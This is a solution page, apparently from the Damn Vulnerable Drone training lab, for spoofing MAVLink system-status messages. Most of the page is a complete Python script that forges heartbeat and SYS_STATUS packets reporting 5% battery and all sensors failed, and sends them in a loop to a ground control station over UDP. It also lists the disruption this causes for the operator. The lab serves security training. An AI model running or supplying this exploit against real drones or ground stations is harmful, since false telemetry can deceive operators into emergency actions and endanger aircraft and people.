# System Status Spoofing

**Category:** Protocol Tampering

**Tagline:** *Spoofing the system status data to mislead the Ground Control Station (GCS) about the drone's system health.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/System-Status-Spoofing)

---

## Description

System Status spoofing involves sending false system status data to the Ground Control Station (GCS) to mislead it about the drone's actual system health. This can cause the operator to make incorrect decisions based on the spoofed data.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [PyMAVLink Documentation](https://mavlink.io/en/mavgen_python/)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Save the following code as `sys-status-spoofing.py`:

```python
from pymavlink import mavutil
from scapy.all import *
import time
import sys

def create_heartbeat(mav):
    return mav.heartbeat_encode(
        type=mavutil.mavlink.MAV_TYPE_QUADROTOR,
        autopilot=mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
        base_mode=mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        custom_mode=3,
        system_status=mavutil.mavlink.MAV_STATE_ACTIVE,
        mavlink_version=3
    ).pack(mav)

def create_sys_status(mav, battery_pct=5, sensors_health=0):
    """
    Spoof system status:
    - battery_pct: fake battery percentage (5 = critical)
    - sensors_health: 0 = report all sensors as failed
    """
    return mav.sys_status_encode(
        onboard_control_sensors_present=0xFFFFFFFF,
        onboard_control_sensors_enabled=0xFFFFFFFF,
        onboard_control_sensors_health=sensors_health,  # 0 = all failed
        load=500,           # CPU load (‰)
        voltage_battery=int((battery_pct / 100) * 12600),  # mV
        current_battery=-1,
        battery_remaining=battery_pct,  # percent
        drop_rate_comm=0,
        errors_comm=0,
        errors_count1=999,  # Fake error count
        errors_count2=999,
        errors_count3=0,
        errors_count4=0
    ).pack(mav)

def spoof_system_status(target_ip, target_port):
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem = 1
    mav.srcComponent = 1

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"Spoofing system status to {target_ip}:{target_port}")

    while True:
        # Send spoofed heartbeat + sys_status
        hb = create_heartbeat(mav)
        sock.sendto(hb, (target_ip, target_port))

        # Report 5% battery and all sensors failed
        ss = create_sys_status(mav, battery_pct=5, sensors_health=0)
        sock.sendto(ss, (target_ip, target_port))
        print("Sent spoofed: battery=5%, all sensors FAILED")
        time.sleep(1)

if __name__ == '__main__':
    target_ip = sys.argv[1] if len(sys.argv) > 1 else '10.13.0.3'
    spoof_system_status(target_ip, 14550)
```

### Step 3. Run the Script

```bash
python3 sys-status-spoofing.py 10.13.0.3
```

### Expected Impact

- GCS shows critical battery warning (operator may trigger emergency RTL)
- GCS shows sensor failures (operator loses confidence in drone state)
- Combined with GPS spoofing: complete situational awareness disruption
